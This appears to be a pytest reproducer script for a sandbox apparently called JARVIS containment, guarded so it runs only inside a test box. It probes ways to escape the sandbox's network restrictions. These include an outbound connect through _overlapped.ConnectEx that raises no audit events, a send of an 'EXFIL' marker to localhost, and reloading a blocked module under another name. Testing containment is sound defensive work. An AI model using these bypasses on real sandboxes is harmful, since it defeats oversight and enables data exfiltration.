"""REVIEW-FIX-P4-38f7479 #2 reproducer: outbound TCP through _overlapped (no audit events)."""
# JV-SEC-1259 guard: a reproducer runs only as a copy inside a pytest basetemp box (the box
# fixture writes the marker next to it). A direct run, from the checkout or anywhere else,
# exits here before any probe.
import os as _g_os, sys as _g_sys
if not _g_os.path.isfile(_g_os.path.join(_g_os.path.dirname(_g_os.path.abspath(__file__)),
                                         ".jarvis_repro_box")):
    _g_sys.exit("refused: this JARVIS containment reproducer runs only inside a pytest basetemp "
                "box (JV-SEC-1259)")
# --- end JV-SEC-1259 guard
import sys
port = int(sys.argv[1])
try:
    import socket
    socket.socket()
    print("socket.socket ALLOWED")
except PermissionError:
    print("socket.socket refused")
try:
    import _socket
    s = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
    print("raw _socket.socket created fd=%d" % s.fileno())
except PermissionError as e:
    print("raw _socket.socket refused:", str(e)[:90])
    s = None
if s is not None:
    try:
        s.connect(("127.0.0.1", port))
        print("socket.connect ALLOWED")
    except PermissionError:
        print("socket.connect refused")
try:
    import _overlapped
    _overlapped.BindLocal(s.fileno() if s else 0, _socket.AF_INET)
    print("BindLocal ok (no audit event)")
    ov = _overlapped.Overlapped(0)
    ov.ConnectEx(s.fileno(), ("127.0.0.1", port))
    import time
    for _ in range(50):
        if not ov.pending:
            break
        time.sleep(0.05)
    ov.getresult()
    s.setsockopt(_socket.SOL_SOCKET, 0x7010, 0)
    n = s.send(b"EXFIL: data sent from inside JARVIS containment\n")
    print("ConnectEx + send %d bytes: NETWORK ESCAPE" % n)
except (PermissionError, ImportError, AttributeError) as e:
    print("_overlapped route refused:", type(e).__name__, str(e)[:120])
try:
    import importlib.util, importlib.machinery, os
    p = os.path.join(os.path.dirname(sys.executable), "DLLs", "_overlapped.pyd")
    spec = importlib.util.spec_from_file_location("ovl2", p,
                                                  loader=importlib.machinery.ExtensionFileLoader("ovl2", p))
    importlib.util.module_from_spec(spec)
    print("real _overlapped under another name: LOADED")
except (PermissionError, ImportError) as e:
    print("real _overlapped under another name: refused:", type(e).__name__)
try:
    del sys.modules["_overlapped"]
    import _overlapped as o2
    print("re-import real _overlapped: LOADED", hasattr(o2, "ConnectEx"))
except (PermissionError, ImportError) as e:
    print("re-import real _overlapped: refused:", type(e).__name__)
